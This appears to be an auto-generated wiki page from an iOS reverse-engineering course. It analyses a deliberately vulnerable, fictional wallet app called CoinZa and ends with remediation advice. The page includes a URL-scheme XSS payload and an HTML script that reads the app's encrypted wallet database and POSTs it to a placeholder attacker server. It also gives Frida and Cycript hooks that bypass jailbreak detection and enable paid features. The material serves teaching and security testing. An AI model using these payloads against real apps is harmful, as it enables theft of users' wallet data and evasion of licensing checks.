<!-- source: DeepWiki mcp.deepwiki.com · repo ivRodriguezCA/RE-iOS-Apps · page 4 CoinZa Application Case Study · fetched 2026-11-16 -->

# CoinZa Application Case Study

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-3/Solutions.md](Module-3/Solutions.md)
- [Module-4/README.md](Module-4/README.md)

</details>



This document provides a comprehensive security analysis of the CoinZa iOS application, a fictional cryptocurrency wallet app created as a learning resource for iOS reverse engineering. It examines architectural components, identifies security vulnerabilities, and demonstrates exploitation techniques that highlight common mobile application security pitfalls.

For general information about iOS reverse engineering techniques, see [iOS Reverse Engineering Process](#3).

## 1. CoinZa Application Overview

CoinZa is a cryptocurrency wallet application that allows users to create wallets, manage balances, and access features like a whitepaper. The application features both free and "pro" versions, with the latter offering additional benefits such as balance increase bonuses.

```mermaid
graph TD
    User["User"]
    subgraph "CoinZa Application"
        UI["User Interface"]
        BL["Business Logic"]
        DS["Data Storage"]
        
        UI --> |"Displays"| BL
        BL --> |"Reads/Writes"| DS
    end
    
    subgraph "External Systems"
        Web["Web Content"]
        API["GitHub Raw API"]
    end
    
    User --> |"Interacts with"| UI
    BL --> |"Downloads whitepaper"| API
    UI --> |"Shows"| Web
```

Sources: [Module-4/README.md:9-18](), [Module-4/README.md:476-486]()

## 2. Application Architecture

### 2.1 Key Components

```mermaid
graph TD
    subgraph "User Interface Components"
        InitialVC["InitialViewController"]
        WebVC["WebViewController"]
        WalletDetailVC["WalletDetailViewController"]
        NavController["UINavigationController"]
    end
    
    subgraph "Core Components"
        AppDelegate["AppDelegate - URL Handler"]
        Utils["Utils - Security & Database Manager"]
    end
    
    subgraph "Data Storage"
        SQLCipher["sqlcipher.db - Wallet Storage"]
        NSUserDefaults["NSUserDefaults - App Settings"]
        Firebase["Firebase Backend Services"]
    end
    
    InitialVC --> |"Presents"| WebVC
    InitialVC --> |"Presents"| WalletDetailVC
    InitialVC --> |"Uses"| Utils
    AppDelegate --> |"URL Scheme Handling"| WebVC
    Utils --> |"Manages"| SQLCipher
    Utils --> |"Downloads"| Whitepaper["coinza.html Whitepaper"]
    WalletDetailVC --> |"Reads/Writes"| NSUserDefaults
    Utils --> |"Connects to"| Firebase
```

The application's architecture consists of several key components:

| Component | Purpose | Security Concern |
|-----------|---------|------------------|
| InitialViewController | Main entry screen, checks jailbreak status | Contains client-side security check |
| WebViewController | Displays HTML content including whitepaper | Insecure rendering of user input |
| WalletDetailViewController | Manages wallet balances and transactions | Client-side validation of pro features |
| Utils | Utility class with security and database functions | Contains hardcoded encryption key reference |
| AppDelegate | Handles URL schemes and lifecycle events | Insecure URL parameter handling |
| SQLCipher Database | Stores wallet data (public/private keys, balance) | Uses same encryption key for all installations |
| NSUserDefaults | Stores application settings including "pro" status | Client-side setting can be manipulated |

Sources: [Module-4/README.md:31-69](), [Module-4/README.md:76-101](), [Module-4/README.md:150-181](), [Module-4/README.md:230-238](), [Module-3/Solutions.md:10-12]()

### 2.2 Database Schema

The CoinZa application uses SQLCipher to encrypt its local database with a schema defined as:

```sql
CREATE TABLE IF NOT EXISTS Wallets (
    publicKey  CHAR(100) NOT NULL,
    privateKey CHAR(100) NOT NULL,
    username   CHAR(100) NOT NULL,
    balance    REAL NOT NULL,
    PRIMARY KEY (publicKey)
);
```

Sources: [Module-4/README.md:90-91]()

## 3. Security Vulnerabilities

```mermaid
flowchart TD
    subgraph "CoinZa Security Vulnerabilities"
        Config["Configuration Issues"]
        Implement["Implementation Flaws"]
        ThirdParty["Third-party Vulnerabilities"]
    end
    
    Config --> Firebase["Firebase Admin SDK Exposure"]
    Config --> SQLKey["Hardcoded SQLCipher Key"]
    Config --> ATS["Disabled App Transport Security"]
    Config --> URLScheme["Insecure Custom URL Scheme"]
    
    Implement --> WebView["Insecure WebView Implementation"]
    Implement --> Jailbreak["Bypassable Jailbreak Detection"]
    Implement --> ClientVal["Client-side Feature Validation"]
    
    ThirdParty --> AFNetworking["AFNetworking 2.5.1 SSL Validation Bug"]
    
    WebView --> XSS["Enables XSS Attacks"]
    WebView --> FileAccess["Local File System Access"]
    
    AFNetworking --> MitM["Enables MitM Attacks"]
    ATS --> MitM
    
    Jailbreak --> RuntimeManip["Runtime Manipulation"]
    ClientVal --> RuntimeManip
```

Sources: [Module-3/Solutions.md:1-22](), [Module-4/README.md:33-67](), [Module-4/README.md:71-146](), [Module-4/README.md:149-225]()

### 3.1 Configuration Issues

#### 3.1.1 Firebase Admin SDK Exposure

The application includes a Firebase Admin SDK configuration file (`coinza-c7e97-firebase-adminsdk-ok3f8-df3457e3e8.json`) in its bundle. This file contains a private key that grants administrative access to the Firebase backend services.

**Security Impact**: An attacker can extract this file and use the private key to impersonate the application server, potentially accessing or modifying all backend data.

Sources: [Module-3/Solutions.md:3-8]()

#### 3.1.2 Hardcoded SQLCipher Key

The application uses a hardcoded encryption key (stored in `Info.plist` under `SQLCIPHER_KEY`) for its SQLCipher database. This means every installation of the application uses the same encryption key.

**Security Impact**: If an attacker obtains this key through reverse engineering, they can decrypt any database from any installation of the application, compromising all user data.

Sources: [Module-3/Solutions.md:10-12](), [Module-4/README.md:76-101]()

#### 3.1.3 Disabled App Transport Security

The application has App Transport Security disabled (`NSAllowsArbitraryLoads` set to `true`), allowing connections to servers with weak TLS configurations.

**Security Impact**: Increases vulnerability to MitM attacks by allowing insecure network connections.

Sources: [Module-3/Solutions.md:14-16]()

#### 3.1.4 Insecure Custom URL Scheme

The application registers a custom URL scheme (`coinza://`) but fails to properly validate input passed through it.

**Security Impact**: Allows other applications to launch CoinZa with malicious parameters.

Sources: [Module-3/Solutions.md:18](), [Module-4/README.md:33-69]()

### 3.2 Implementation Flaws

#### 3.2.1 Insecure WebView Implementation

The application passes unvalidated URL parameters directly to a WebView:

```objective-c
r20 = [[r19 stringByReplacingOccurrencesOfString:@"news/" withString:@""] retain];
r0 = [r22 instantiateViewControllerWithIdentifier:@"WebViewController"];
r0 = [r0 configureWithHTMLString:r20];
```

**Security Impact**: Enables XSS attacks and access to the application's local file system.

Sources: [Module-4/README.md:33-67](), [Module-4/README.md:71-146]()

#### 3.2.2 Bypassable Jailbreak Detection

The application checks for jailbreak status using the `isJailbroken` method:

```objective-c
if (objc_msgSend(@class(Utils), @selector(isJailbroken)) != 0x0) {
    // Display alert and prevent app usage
}
```

**Security Impact**: Can be bypassed using runtime manipulation tools like Cycript or Frida.

Sources: [Module-4/README.md:227-303]()

#### 3.2.3 Client-side Feature Validation

The application relies on client-side checks for enabling "pro" features:

```objective-c
r0 = [NSUserDefaults standardUserDefaults];
if (objc_msgSend(r0, @selector(boolForKey:)) != 0x0) {
    // Enable Pro features - add 20% bonus
}
```

**Security Impact**: Allows unauthorized access to premium features through runtime manipulation.

Sources: [Module-4/README.md:344-375]()

### 3.3 Third-party Vulnerabilities

#### 3.3.1 AFNetworking SSL Validation Bug

The application uses AFNetworking 2.5.1, which contains a vulnerability that breaks SSL certificate validation:

```objective-c
r20 = [[AFURLSessionManager alloc] initWithSessionConfiguration:[[NSURLSessionConfiguration defaultSessionConfiguration] retain]];
// ... 
r25 = [[NSURLRequest requestWithURL:[[NSURL URLWithString:@"https://raw.githubusercontent.com/ivRodriguezCA/RE-iOS-Apps-Extras-Github/master/Files/coinza.html"] retain]] retain];
r0 = [r20 downloadTaskWithRequest:r25 progress:0x0 destination:&var_78 completionHandler:&var_A0];
```

**Security Impact**: Allows MitM attacks, even when HTTPS is used.

Sources: [Module-3/Solutions.md:20-22](), [Module-4/README.md:149-225]()

## 4. Exploitation Techniques

### 4.1 URL Scheme Injection

```mermaid
sequenceDiagram
    participant User
    participant Safari as "Mobile Safari"
    participant CoinZa as "CoinZa App"
    participant WebVC as "WebViewController"
    
    User->>Safari: Pastes malicious URL
    Safari->>Safari: Recognizes coinza:// scheme
    Safari->>User: Asks to open CoinZa
    User->>Safari: Confirms
    Safari->>CoinZa: Opens with URL
    CoinZa->>CoinZa: AppDelegate processes URL
    CoinZa->>WebVC: Creates with HTML from URL
    WebVC->>WebVC: Renders malicious content
    WebVC->>CoinZa: Presents web content
    CoinZa->>User: Shows attacker-controlled content
```

An attacker can craft a URL with the `coinza://news/` scheme containing malicious HTML and JavaScript:

```
coinza://news/<html><body><script>document.location = 'https://google.com';</script></body></html>
```

When a user opens this URL in Safari, the CoinZa application will launch and render the HTML/JavaScript content without sanitization.

Sources: [Module-4/README.md:33-69]()

### 4.2 Cross-Site Scripting (XSS) for File Access

By leveraging the URL scheme vulnerability, an attacker can inject JavaScript that accesses the application's local files and exfiltrates data to a remote server:

```html
<html>
   <body>
      <script>
         function loadFile() {
            var xmlhttp = new XMLHttpRequest();
            documentsPath = document.URL.split('/').slice(0, -1).join('/');
            filePath = documentsPath + '/' + 'sqlcipher.db';
            xmlhttp.onreadystatechange = function() {
               if (xmlhttp.readyState == 4) {
                  if (xmlhttp.responseText.length > 0) {
                    var xmlhttp2 = new XMLHttpRequest();
                    xmlhttp2.open("POST","http://<attacker-server>",false);
                    xmlhttp2.send(xmlhttp.responseText);
                  }
               }
            };
            xmlhttp.open('GET', filePath, true);
            xmlhttp.send();
         }
         window.onload = loadFile;
      </script>
      <p>Hello World</p>
   </body>
</html>
```

This script reads the SQLCipher database file and sends it to an attacker-controlled server. Combined with the hardcoded encryption key, this allows the attacker to access all wallet data.

Sources: [Module-4/README.md:71-146]()

### 4.3 Man-in-the-Middle (MitM) Attack

```mermaid
sequenceDiagram
    participant User
    participant CoinZa as "CoinZa App"
    participant Attacker as "Attacker (bettercap)"
    participant Server as "GitHub Server"
    
    User->>CoinZa: Opens app
    CoinZa->>CoinZa: InitialViewController loads
    CoinZa->>CoinZa: Calls Utils.downloadWhitePaper
    
    CoinZa->>Attacker: Sends HTTPS request (believes it's to GitHub)
    Attacker->>Attacker: Presents fake SSL certificate
    
    note over CoinZa,Attacker: AFNetworking 2.5.1 accepts invalid certificate
    
    Attacker->>Server: Forwards request to actual server
    Server->>Attacker: Returns legitimate whitepaper
    Attacker->>Attacker: Modifies whitepaper content
    Attacker->>CoinZa: Returns modified content
    
    CoinZa->>User: Displays malicious whitepaper
```

Using tools like `bettercap`, an attacker can:

1. Perform ARP spoofing to redirect device traffic
2. Present fake SSL certificates
3. Intercept and modify traffic

The vulnerable AFNetworking version combined with disabled ATS allows these attacks to succeed.

Sources: [Module-4/README.md:149-225]()

### 4.4 Jailbreak Detection Bypass

On a jailbroken device, runtime manipulation tools like Cycript or Frida can bypass security controls:

**Using Cycript:**
```javascript
Utils.constructor.prototype['isJailbroken'] = function() { return NO; }
```

**Using Frida:**
```javascript
function bypassJailbreakDetection() {
    try {
        var hook = ObjC.classes.Utils['+ isJailbroken'];
        Interceptor.attach(hook.implementation, {
            onLeave: function(oldValue) {
                _newValue = ptr("0x0");
                oldValue.replace(_newValue);
            }
        });
    } catch(err) {
        console.log("[-] Error: " + err.message);
    }
}
```

This technique modifies the application's behavior at runtime to bypass security checks.

Sources: [Module-4/README.md:227-343]()

### 4.5 Enabling Pro Features

The "pro" features (20% bonus on wallet balance) can be enabled through runtime manipulation:

```javascript
function setProVersion() {
    var userDefaultsClass = ObjC.classes.NSUserDefaults.standardUserDefaults();
    userDefaultsClass.setObject_forKey_('YES', 'isProVersion');
}
```

This changes the client-side setting that controls premium functionality.

Sources: [Module-4/README.md:344-480]()

## 5. Security Recommendations

Based on the identified vulnerabilities, the following security improvements are recommended:

### 5.1 Configuration Security

| Vulnerability | Recommendation |
|---------------|----------------|
| Firebase Admin SDK | Remove from client app; store on secure server |
| Hardcoded SQLCipher Key | Generate unique key per installation; store in iOS Keychain |
| Disabled ATS | Enable ATS; update server TLS configurations if needed |
| Insecure URL Scheme | Implement proper validation for all URL parameters |

### 5.2 Implementation Security

| Vulnerability | Recommendation |
|---------------|----------------|
| Insecure WebView | Never render user input directly; sanitize all content |
| Jailbreak Detection | Implement multiple detection methods; move critical functionality server-side |
| Client-side Validation | Implement server-side validation for premium features |
| AFNetworking 2.5.1 | Update to latest version; implement certificate pinning |

## 6. Conclusion

The CoinZa application demonstrates several common security vulnerabilities in mobile applications:

1. Client-side security controls that can be bypassed
2. Insecure handling of user input
3. Hardcoded secrets in client code
4. Vulnerable third-party dependencies
5. Improper implementation of WebViews

These vulnerabilities highlight the importance of implementing proper security controls in mobile applications, including server-side validation, secure storage of sensitive information, proper input sanitization, and regular updates to third-party dependencies.

While the CoinZa application is fictional, the vulnerabilities it contains are representative of real-world issues commonly found in production mobile applications.

Sources: [Module-4/README.md:483-486]()

---

